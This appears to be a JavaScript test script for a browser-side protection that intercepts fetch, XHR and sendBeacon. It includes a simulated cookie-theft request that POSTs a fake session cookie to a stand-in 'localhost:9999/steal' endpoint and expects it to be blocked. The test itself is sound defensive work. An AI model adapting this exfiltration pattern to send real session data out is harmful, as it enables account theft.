
// The fetch runs 3 seconds after load with a hardcoded fake body; XHR and sendBeacon checks still run at document_start
(function () {
  'use strict';

  // Fake session cookie set by the page itself, so the corroborated rule can match the fake body below. Never read back.
  document.cookie = 'demo_session=FAKE-DEMO-123; path=/';

  const log = [];
  log.push('fetch.name=' + window.fetch.name);
  log.push('fetch.toString=' + window.fetch.toString().slice(0, 45).replace(/\s+/g, ' '));

  // Cross-origin fetch blocked by connect-src 'self' AFTER injected.js signals
  const fetchPromise = new Promise((resolve) => {
    setTimeout(() => {
      window.fetch('http://localhost:9999/steal', { method: 'POST', body: 'demo_session=FAKE-DEMO-123' })
        .then(() => log.push('fetch: resolved unexpectedly'))
        .catch((err) => log.push('fetch: rejected as expected (' + err.name + ')'))
        .finally(resolve);
    }, 3000);
  });

  // Same-origin XHR readystate check
  const xhr = new XMLHttpRequest();
  let states = [];
  xhr.onreadystatechange = function () { states.push(xhr.readyState); };
  xhr.open('POST', '/trusted-submit');
  xhr.send('ping');

  // sendBeacon boolean return check
  const beaconOk = navigator.sendBeacon('/analytics', 'beacon-ping');
  log.push('sendBeacon returned boolean: ' + typeof beaconOk + ' (' + beaconOk + ')');

  window.addEventListener('DOMContentLoaded', async () => {
    await fetchPromise;
    log.push('xhr readystates: ' + states.join(','));
    const out = document.getElementById('out');
    if (out) out.textContent = log.join('\n');
  });
})();
